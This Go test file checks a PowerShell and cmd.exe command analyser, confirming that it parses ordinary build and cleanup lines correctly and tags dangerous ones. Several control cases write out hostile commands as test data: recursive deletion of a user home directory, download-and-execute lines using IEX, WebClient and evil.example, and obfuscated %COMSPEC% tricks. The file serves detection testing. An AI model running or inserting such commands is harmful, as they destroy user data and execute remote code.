package shellx

// Ordinary PowerShell and cmd.exe lines, each with what the real PowerShell
// 7.5 parser and parameter binder does with it (or, for cmd.exe, what
// Microsoft's documented grammar says). The analyser must find the same
// commands, paths and switches, and must not tag an ordinary statement as
// obfuscation: a rule reads these facts, so a wrong parse is a missed alert
// or a false one. Controls keep the detections these lines sit next to.

import (
	"slices"
	"strings"
	"testing"
)

type winCase struct {
	id      string
	hint    Dialect
	line    string
	cmds    []string // exact command names, in order ("" = not checked)
	reads   []string // exact (nil = not checked; empty non-nil = must be empty)
	writes  []string
	deletes []string
	has     []string // Destructive/Obfuscation/Opaque tags that must be present
	hasNot  []string // tags that must be absent
	noExec  bool     // ExecutesPaths must be empty
	parseOK bool
	args    map[string][]string // command name -> exact args
	env     []string
}

var noneW = []string{}

func winCases() []winCase {
	H := `C:\Users\dev`
	return []winCase{
		{id: "crlf-copy-crlf", hint: PowerShell, line: "Copy-Item `\r\n  -Path .\\bin\\app.exe `\r\n  -Destination .\\dist", cmds: []string{"copy-item"}, reads: []string{`bin\app.exe`}, writes: []string{"dist"}, parseOK: true},
		{id: "crlf-rm-crlf", hint: PowerShell, line: "Remove-Item " + H + " `\r\n  -Recurse -Force", cmds: []string{"remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "crlf-rm-lf-control", hint: PowerShell, line: "Remove-Item " + H + " `\n  -Recurse -Force", cmds: []string{"remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "crlf-cmd-caret-crlf", hint: Cmd, line: "rd /s /q ^\r\n " + H, cmds: []string{"rd"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "crlf-crlf-statements", hint: PowerShell, line: "Get-Content .\\a.txt\r\nRemove-Item .\\b.txt\r\n", cmds: []string{"get-content", "remove-item"}, reads: []string{"a.txt"}, deletes: []string{"b.txt"}, parseOK: true},
		{id: "stream-1gt", hint: PowerShell, line: `Write-Output "done" 1> .\out.txt`, cmds: []string{"write-output"}, writes: []string{"out.txt"}, args: map[string][]string{"write-output": {"done"}}, parseOK: true},
		{id: "stream-1gtgt", hint: PowerShell, line: `dotnet build 1>> .\build.log`, cmds: []string{"dotnet"}, writes: []string{"build.log"}, args: map[string][]string{"dotnet": {"build"}}, parseOK: true},
		{id: "stream-3gt", hint: PowerShell, line: `Write-Warning "x" 3> .\warn.log`, cmds: []string{"write-warning"}, writes: []string{"warn.log"}, parseOK: true},
		{id: "stream-2gt-control", hint: PowerShell, line: `dotnet build 2> .\err.log`, cmds: []string{"dotnet"}, writes: []string{"err.log"}, parseOK: true},
		{id: "stream-merge-control", hint: PowerShell, line: `dotnet build 2>&1 | Out-File .\all.log`, cmds: []string{"dotnet", "out-file"}, writes: []string{"all.log"}, parseOK: true},
		{id: "typographic-endash", hint: PowerShell, line: "Remove-Item \u2013Recurse \u2013Force .\\build", cmds: []string{"remove-item"}, deletes: []string{"build"}, parseOK: true},
		{id: "typographic-endash-home", hint: PowerShell, line: "Remove-Item \u2014Recurse \u2015Force " + H, cmds: []string{"remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "typographic-squote", hint: PowerShell, line: "Remove-Item \u2018.\\build output\u2019 -Recurse", cmds: []string{"remove-item"}, deletes: []string{"build output"}, parseOK: true},
		{id: "typographic-dquote", hint: PowerShell, line: "Get-Content \u201c.\\release notes.txt\u201d", cmds: []string{"get-content"}, reads: []string{"release notes.txt"}, parseOK: true},
		{id: "typographic-dash-in-quotes-control", hint: PowerShell, line: "Remove-Item '\u2013Recurse'", cmds: []string{"remove-item"}, deletes: []string{"\u2013Recurse"}, parseOK: true},
		{id: "backslash-close-quote", hint: PowerShell, line: `(Get-Item "C:\proj\build\").FullName`, cmds: []string{"get-item"}, args: map[string][]string{"get-item": {`C:\proj\build\`}}, parseOK: true},
		{id: "backslash-close-joinpath", hint: PowerShell, line: `Remove-Item -Recurse -Force (Join-Path "C:\proj\" "bin")`, cmds: []string{"join-path", "remove-item"}, parseOK: true},
		{id: "backslash-close-bare", hint: PowerShell, line: `(Get-ChildItem C:\build\).Count; Remove-Item C:\proj\out\app.pdb`, cmds: []string{"get-childitem", "remove-item"}, deletes: []string{`C:\proj\out\app.pdb`}, args: map[string][]string{"get-childitem": {`C:\build\`}}, parseOK: true},
		{id: "backslash-close-unbalanced", hint: PowerShell, line: `Remove-Item (Join-Path C:\proj out`, cmds: []string{"join-path", "remove-item"}, args: map[string][]string{"join-path": {`C:\proj`, "out"}}, parseOK: false},
		{id: "herestring-assign", hint: PowerShell, line: "$text = @'\nTo clean, run: Remove-Item -Recurse .\\build\n'@\nSet-Content .\\CLEANING.md $text", cmds: []string{"set-content"}, writes: []string{"CLEANING.md"}, deletes: noneW, noExec: true, parseOK: true},
		{id: "herestring-pipe", hint: PowerShell, line: "@'\nhello\n'@ | Set-Content .\\hello.txt", cmds: []string{"set-content"}, writes: []string{"hello.txt"}, noExec: true, parseOK: true},
		{id: "herestring-dq", hint: PowerShell, line: "@\"\nRun .\\build.ps1 to build\n\"@ | Out-File .\\README.txt", cmds: []string{"out-file"}, writes: []string{"README.txt"}, noExec: true, parseOK: true},
		{id: "herestring-var", hint: PowerShell, line: "$body = @\"\nBuild $env:BUILD_NUMBER finished\n\"@\nAdd-Content .\\build.log $body", cmds: []string{"add-content"}, writes: []string{"build.log"}, hasNot: []string{"var_indirection", "dynamic_command"}, noExec: true, parseOK: true},
		{id: "herestring-iex-control", hint: PowerShell, line: "iex @'\nRemove-Item -Recurse -Force " + H + "\n'@", deletes: []string{H}, has: []string{"rm_recursive_home", "eval"}, parseOK: true},
		{id: "herestring-call-control", hint: PowerShell, line: "& @'\nC:\\tools\\x.exe\n'@", cmds: []string{"x"}, parseOK: true},
		{id: "array-sp", hint: PowerShell, line: `Remove-Item .\bin, .\obj -Recurse -Force`, cmds: []string{"remove-item"}, deletes: []string{"bin", "obj"}, parseOK: true},
		{id: "array-nosp", hint: PowerShell, line: `Remove-Item bin,obj -Recurse -Force`, cmds: []string{"remove-item"}, deletes: []string{"bin", "obj"}, parseOK: true},
		{id: "array-gc", hint: PowerShell, line: `Get-Content .\a.txt, .\b.txt`, cmds: []string{"get-content"}, reads: []string{"a.txt", "b.txt"}, parseOK: true},
		{id: "array-copy", hint: PowerShell, line: `Copy-Item .\src\a.txt,.\src\b.txt .\out`, cmds: []string{"copy-item"}, reads: []string{`src\a.txt`, `src\b.txt`}, writes: []string{"out"}, parseOK: true},
		{id: "array-quoted", hint: PowerShell, line: `Remove-Item -Path 'bin','obj' -Recurse`, cmds: []string{"remove-item"}, deletes: []string{"bin", "obj"}, parseOK: true},
		{id: "array-home", hint: PowerShell, line: `Remove-Item -Recurse -Force .\tmp,` + H, cmds: []string{"remove-item"}, deletes: []string{"tmp", H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "array-colon", hint: PowerShell, line: `Remove-Item -Path:bin,obj -Recurse`, cmds: []string{"remove-item"}, deletes: []string{"bin", "obj"}, parseOK: true},
		{id: "array-setcontent", hint: PowerShell, line: `Set-Content .\a.txt,.\b.txt 'x'`, cmds: []string{"set-content"}, writes: []string{"a.txt", "b.txt"}, parseOK: true},
		{id: "array-startproc", hint: PowerShell, line: `Start-Process msbuild -ArgumentList '.\App.sln','/t:Build' -Wait`, cmds: []string{"start-process", "msbuild"}, args: map[string][]string{"msbuild": {`.\App.sln`, "/t:Build"}}, parseOK: true},
		{id: "array-quoted-comma-control", hint: PowerShell, line: `Remove-Item 'a,b'`, cmds: []string{"remove-item"}, deletes: []string{"a,b"}, parseOK: true},
		{id: "array-escaped-comma-control", hint: PowerShell, line: "Remove-Item x`,y", cmds: []string{"remove-item"}, deletes: []string{"x,y"}, parseOK: true},
		{id: "array-copy-two-sources-no-dest", hint: PowerShell, line: `Copy-Item .\a.txt,.\b.txt`, cmds: []string{"copy-item"}, reads: []string{"a.txt", "b.txt"}, writes: noneW, parseOK: true},
		{id: "array-include-list", hint: PowerShell, line: `Remove-Item C:\proj\build\* -Include *.obj,*.pdb -Recurse`, cmds: []string{"remove-item"}, deletes: []string{`C:\proj\build\*`}, parseOK: true},
		{id: "array-copy-exclude-list", hint: PowerShell, line: `Copy-Item .\src\* .\out -Exclude *.obj,*.pdb -Recurse`, cmds: []string{"copy-item"}, reads: []string{`src\*`}, writes: []string{"out"}, parseOK: true},
		{id: "array-native", hint: PowerShell, line: `git log --pretty=format:%h,%s`, cmds: []string{"git"}, args: map[string][]string{"git": {"log", "--pretty=format:%h", "%s"}}, parseOK: true},
		{id: "array-method-args-control", hint: PowerShell, line: `(New-Object Net.WebClient).DownloadFile('http://x.example/a.exe','a.exe'); .\a.exe`, writes: []string{"a.exe"}, parseOK: true},
		{id: "array-posix-control", hint: Posix, line: `rm -rf a,b`, cmds: []string{"rm"}, deletes: []string{"a,b"}, parseOK: true},
		{id: "param-colon", hint: PowerShell, line: `Remove-Item -Path:.\build -Recurse:$true`, cmds: []string{"remove-item"}, deletes: []string{"build"}, parseOK: true},
		{id: "param-colon-home", hint: PowerShell, line: `Remove-Item -Path:` + H + ` -Recurse -Force`, cmds: []string{"remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "param-recurse-false", hint: PowerShell, line: `Remove-Item -Path ` + H + ` -Recurse:$false`, cmds: []string{"remove-item"}, deletes: []string{H}, hasNot: []string{"rm_recursive_home"}, parseOK: true},
		{id: "param-copy-colon", hint: PowerShell, line: `Copy-Item -Path:.\a.txt -Destination:.\b.txt`, cmds: []string{"copy-item"}, reads: []string{"a.txt"}, writes: []string{"b.txt"}, parseOK: true},
		{id: "param-common", hint: PowerShell, line: `Remove-Item .\out -Recurse -Force -ErrorVariable err -WarningAction SilentlyContinue`, cmds: []string{"remove-item"}, deletes: []string{"out"}, parseOK: true},
		{id: "param-copy-errvar", hint: PowerShell, line: `Copy-Item .\a.txt .\b.txt -ErrorVariable e`, cmds: []string{"copy-item"}, reads: []string{"a.txt"}, writes: []string{"b.txt"}, parseOK: true},
		{id: "param-move-warnvar", hint: PowerShell, line: `Move-Item .\a.txt .\b.txt -ErrorAction Stop -WarningVariable w`, cmds: []string{"move-item"}, writes: []string{"b.txt"}, parseOK: true},
		{id: "param-cmd-del-control", hint: Cmd, line: `del /f /q a.txt b.txt`, cmds: []string{"del"}, deletes: []string{"a.txt", "b.txt"}, parseOK: true},
		{id: "param-rm-rf-ps-control", hint: PowerShell, line: `rm -rf ` + H, cmds: []string{"rm"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "cmd-block-if-else", hint: Cmd, line: `if exist build (rd /s /q build) else (echo nothing to clean)`, cmds: []string{"rd", "echo"}, deletes: []string{"build"}, parseOK: true},
		{id: "cmd-block-if-set", hint: Cmd, line: `if /i "%CONFIG%"=="release" (set OPT=1) else (set OPT=0)`, env: []string{"OPT"}, parseOK: true},
		{id: "cmd-block-for-do", hint: Cmd, line: `for %f in (*.log) do (echo removing %f & del "%f")`, cmds: []string{"echo", "del"}, deletes: []string{"%f"}, parseOK: true},
		{id: "cmd-block-for-f", hint: Cmd, line: `for /f "tokens=*" %i in ('git rev-parse HEAD') do set REV=%i`, cmds: []string{"git", "set"}, env: []string{"REV"}, parseOK: true},
		{id: "cmd-block-mkdir", hint: Cmd, line: `if not exist out (mkdir out)`, cmds: []string{"mkdir"}, parseOK: true},
		{id: "cmd-block-home", hint: Cmd, line: `if exist ` + H + ` (rd /s /q ` + H + `)`, cmds: []string{"rd"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "cmd-block-multiline", hint: Cmd, line: "if exist build (\r\n  rd /s /q build\r\n) else (\r\n  echo none\r\n)", cmds: []string{"rd", "echo"}, deletes: []string{"build"}, parseOK: true},
		{id: "cmd-block-paren-arg-control", hint: Cmd, line: `echo (hello) & del "C:\Program Files (x86)\old\a.txt"`, cmds: []string{"echo", "del"}, deletes: []string{`C:\Program Files (x86)\old\a.txt`}, parseOK: true},
		{id: "cmd-glued-rd-glued-sw", hint: Cmd, line: `rd /s/q build`, cmds: []string{"rd"}, deletes: []string{"build"}, parseOK: true},
		{id: "cmd-glued-rd-glued-home", hint: Cmd, line: `rd /s/q ` + H, cmds: []string{"rd"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "cmd-glued-del-glued-sw", hint: Cmd, line: `del /f/s/q build\*.*`, cmds: []string{"del"}, deletes: []string{`build\*.*`}, parseOK: true},
		{id: "cmd-glued-rd-glued-name", hint: Cmd, line: `rd/s/q ` + H, cmds: []string{"rd"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, noExec: true, parseOK: true},
		{id: "cmd-glued-del-glued-name", hint: Cmd, line: `del/q build\app.pdb`, cmds: []string{"del"}, deletes: []string{`build\app.pdb`}, noExec: true, parseOK: true},
		{id: "cmd-glued-xcopy", hint: Cmd, line: `xcopy src dist /e/i/y`, cmds: []string{"xcopy"}, reads: []string{"src"}, writes: []string{"dist"}, parseOK: true},
		{id: "cmd-glued-dir", hint: Cmd, line: `dir/b src`, cmds: []string{"dir"}, noExec: true, parseOK: true},
		{id: "cmd-glued-path-control", hint: Cmd, line: `tools/bin/build.exe /q`, cmds: []string{"build"}, parseOK: true},
		{id: "cmd-glued-winpath-control", hint: Cmd, line: `C:\tools\x.exe /s/q`, cmds: []string{"x"}, parseOK: true},
		{id: "cmd-varmod-date", hint: Cmd, line: `echo started > build-%DATE:~0,4%.log`, cmds: []string{"echo"}, hasNot: []string{"var_indirection"}, parseOK: true},
		{id: "cmd-varmod-set", hint: Cmd, line: `set SHORT=%NAME:~0,3%`, hasNot: []string{"var_indirection"}, env: []string{"SHORT"}, parseOK: true},
		{id: "cmd-varmod-replace", hint: Cmd, line: `set P=%CD:\=/%`, hasNot: []string{"var_indirection"}, env: []string{"P"}, parseOK: true},
		{id: "cmd-varmod-cmdword-control", hint: Cmd, line: `%COMSPEC:~-7,3% /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "cmd-varmod-built-control", hint: Cmd, line: `set X=%COMSPEC:~-7,3%& %X% /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "statement-if", hint: PowerShell, line: `if ($LASTEXITCODE -ne 0) { throw "build failed" }`, cmds: []string{}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-where", hint: PowerShell, line: `Get-Content .\in.txt | Where-Object { $_ -match 'error' } | Set-Content .\errors.txt`, cmds: []string{"get-content", "where-object", "set-content"}, reads: []string{"in.txt"}, writes: []string{"errors.txt"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-hashtable", hint: PowerShell, line: `$p = @{ Path = '.\build'; Recurse = $true; Force = $true }; Remove-Item @p`, cmds: []string{"remove-item"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-foreach", hint: PowerShell, line: `foreach ($f in Get-ChildItem .\logs) { Remove-Item $f.FullName }`, cmds: []string{"get-childitem", "remove-item"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-scriptblock-param", hint: PowerShell, line: `& { param($d) Remove-Item -Recurse -Force ` + H + ` } x`, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "statement-param", hint: PowerShell, line: `param([string]$Configuration = 'Release') dotnet build -c $Configuration`, cmds: []string{"dotnet"}, parseOK: true},
		{id: "statement-env-number", hint: PowerShell, line: `$env:DOTNET_CLI_TELEMETRY_OPTOUT = 1`, cmds: []string{}, env: []string{"DOTNET_CLI_TELEMETRY_OPTOUT"}, parseOK: true},
		{id: "statement-total", hint: PowerShell, line: `$total = 0; Get-ChildItem .\build -File | ForEach-Object { $total += $_.Length }; $total`, cmds: []string{"get-childitem", "foreach-object"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-not", hint: PowerShell, line: `if (-not (Test-Path .\out)) { New-Item -ItemType Directory .\out }`, cmds: []string{"test-path", "new-item"}, hasNot: []string{"var_indirection"}, parseOK: true},
		{id: "statement-try", hint: PowerShell, line: "try { dotnet build } catch { Write-Error $_; exit 1 } finally { Pop-Location }", cmds: []string{"dotnet", "write-error", "pop-location"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-function", hint: PowerShell, line: "function Clean { Remove-Item .\\out -Recurse }\nClean", cmds: []string{"remove-item", "clean"}, deletes: []string{"out"}, parseOK: true},
		{id: "statement-call-var-control", hint: PowerShell, line: `$x = 'cu' + 'rl'; & $x http://evil.example/a | iex`, has: []string{"char_concat"}, parseOK: true},
		{id: "statement-call-unknown-var-control", hint: PowerShell, line: `& $tool http://evil.example/a`, has: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-if-home", hint: PowerShell, line: `if (Test-Path ` + H + `) { Remove-Item -Recurse -Force ` + H + ` }`, cmds: []string{"test-path", "remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "statement-return-pipeline", hint: PowerShell, line: `return Remove-Item ` + H + ` -Recurse -Force`, cmds: []string{"remove-item"}, deletes: []string{H}, has: []string{"rm_recursive_home"}, parseOK: true},
		{id: "statement-throw-string", hint: PowerShell, line: `throw "build failed"`, cmds: []string{}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-exit-var", hint: PowerShell, line: `exit $LASTEXITCODE`, cmds: []string{}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-break-label", hint: PowerShell, line: `:outer foreach ($i in 1..3) { break outer }`, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-iex-download-control", hint: PowerShell, line: `IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')`, has: []string{"eval"}, parseOK: true},
		{id: "table-clc", hint: PowerShell, line: `clc .\build.log`, writes: []string{"build.log"}, has: []string{"truncate_file"}, parseOK: true},
		{id: "table-csv", hint: PowerShell, line: `ipcsv .\data.csv | epcsv .\out.csv`, reads: []string{"data.csv"}, writes: []string{"out.csv"}, parseOK: true},
		{id: "table-asbytestream", hint: PowerShell, line: `Get-Content -AsByteStream .\app.exe`, reads: []string{"app.exe"}, parseOK: true},
		{id: "table-tee-a", hint: PowerShell, line: `dotnet build | tee -a .\build.log`, writes: []string{"build.log"}, parseOK: true},
		{id: "table-simplematch-si", hint: PowerShell, line: `Select-String -Si TODO .\src\a.cs`, reads: []string{`src\a.cs`}, parseOK: true},
		{id: "param-literalpath-brackets", hint: PowerShell, line: `Copy-Item -LiteralPath '.\file[1].txt' -Destination .\out\`, reads: []string{"file[1].txt"}, writes: []string{"out"}, parseOK: true},
		{id: "param-literalpath-colon", hint: PowerShell, line: `Get-Content -LiteralPath:.\file[1].txt`, reads: []string{"file[1].txt"}, parseOK: true},
		{id: "param-lp-list", hint: PowerShell, line: `Get-Content -LP .\a[1].txt,.\b[2].txt`, reads: []string{"a[1].txt", "b[2].txt"}, parseOK: true},
		{id: "param-path-brackets-control", hint: PowerShell, line: `Get-Content '.\file[1].txt'`, reads: []string{"file1.txt"}, parseOK: true},
		{id: "cmd-varmod-program-files", hint: Cmd, line: `"%ProgramFiles%\MSBuild\Current\Bin\MSBuild.exe" App.sln /p:Configuration=Release`, cmds: []string{"msbuild"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-script-root-program", hint: PowerShell, line: `& "$PSScriptRoot\tools\nuget.exe" restore .\App.sln`, cmds: []string{"nuget"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-env-program", hint: PowerShell, line: `& "$env:ProgramFiles\Git\bin\git.exe" status`, cmds: []string{"git"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "cmd-varmod-program-name-control", hint: Cmd, line: `"%ProgramFiles%\%TOOL%.exe" /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "cmd-varmod-glued-control", hint: Cmd, line: `%X%y\tool.exe /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "cmd-varmod-bare-control", hint: Cmd, line: `%TOOL% /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "statement-var-program-name-control", hint: PowerShell, line: `& "$dir\$name.exe" /c calc`, has: []string{"var_indirection"}, parseOK: true},
		{id: "statement-substring-dir-control", hint: Cmd, line: `%COMSPEC:~0,10%\cmd.exe /c calc`, has: []string{"var_indirection"}, parseOK: true},
		// A loop label names the loop; the statement is the loop.
		{id: "statement-label-loop", hint: PowerShell, line: `:outer foreach ($f in Get-ChildItem .\logs) { Remove-Item .\old.log; break outer }`, cmds: []string{"get-childitem", "remove-item"}, deletes: []string{"old.log"}, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		// Only an operator may follow a variable that opens a PowerShell
		// statement; the real parser rejects anything else. A POSIX line
		// read in this dialect runs the program the variable names, so it
		// keeps the tags it has as POSIX.
		{id: "statement-var-operators-control", hint: PowerShell, line: "$x -ceq 'a'\n$y -isplit ','\n$z ?? 'd'\n$n --\n$a/2\n$p -f 'b'", cmds: noneW, hasNot: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-var-then-word", hint: PowerShell, line: `$B foo`, has: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-var-then-param", hint: PowerShell, line: `$x -lc 'rm -rf ~'`, has: []string{"var_indirection", "dynamic_command"}, parseOK: true},
		{id: "statement-var-glued-path", hint: PowerShell, line: `$P/lib/tool.sh --flag`, has: []string{"var_indirection"}, parseOK: true},
		{id: "statement-var-glued-backslash", hint: PowerShell, line: `$PSScriptRoot\tools\nuget.exe restore`, has: []string{"var_indirection"}, parseOK: true},
		{id: "table-update", hint: PowerShell, line: `Compress-Archive -Update .\src .\a.zip`, reads: []string{"src"}, writes: []string{"a.zip"}, parseOK: true},
	}
}

func winSame(a, b []string) bool {
	if len(a) == 0 && len(b) == 0 {
		return true
	}
	return slices.Equal(a, b)
}

func TestWindowsOrdinaryLines(t *testing.T) {
	for _, c := range winCases() {
		t.Run(c.id, func(t *testing.T) {
			f := AnalyzeWith(c.line, c.hint, Options{OS: "windows"})
			var names []string
			for _, k := range f.Commands {
				names = append(names, k.Name)
			}
			show := strings.NewReplacer("\r", "<CR>", "\n", "<LF>").Replace(c.line)
			if c.cmds != nil && !winSame(names, c.cmds) {
				t.Errorf("%s\n  commands = %q, want %q", show, names, c.cmds)
			}
			if c.reads != nil && !winSame(f.Reads, c.reads) {
				t.Errorf("%s\n  Reads = %q, want %q", show, f.Reads, c.reads)
			}
			if c.writes != nil && !winSame(f.Writes, c.writes) {
				t.Errorf("%s\n  Writes = %q, want %q", show, f.Writes, c.writes)
			}
			if c.deletes != nil && !winSame(f.Deletes, c.deletes) {
				t.Errorf("%s\n  Deletes = %q, want %q", show, f.Deletes, c.deletes)
			}
			tags := append(append(append([]string{}, f.Destructive...), f.Obfuscation...), f.Opaque...)
			for _, w := range c.has {
				if !slices.Contains(tags, w) {
					t.Errorf("%s\n  tag %q missing (have %q)", show, w, tags)
				}
			}
			for _, w := range c.hasNot {
				if slices.Contains(tags, w) {
					t.Errorf("%s\n  tag %q present (have %q)", show, w, tags)
				}
			}
			if c.noExec && len(f.ExecutesPaths) > 0 {
				t.Errorf("%s\n  ExecutesPaths = %q, want none", show, f.ExecutesPaths)
			}
			if f.ParseOK != c.parseOK {
				t.Errorf("%s\n  ParseOK = %v, want %v", show, f.ParseOK, c.parseOK)
			}
			for name, want := range c.args {
				found := false
				for _, k := range f.Commands {
					if k.Name == name {
						found = true
						if !winSame(k.Args, want) {
							t.Errorf("%s\n  %s args = %q, want %q", show, name, k.Args, want)
						}
						break
					}
				}
				if !found {
					t.Errorf("%s\n  command %q not found in %q", show, name, names)
				}
			}
			for _, e := range c.env {
				if !slices.Contains(f.EnvAssign, e) {
					t.Errorf("%s\n  EnvAssign %q missing (have %q)", show, e, f.EnvAssign)
				}
			}
		})
	}
}
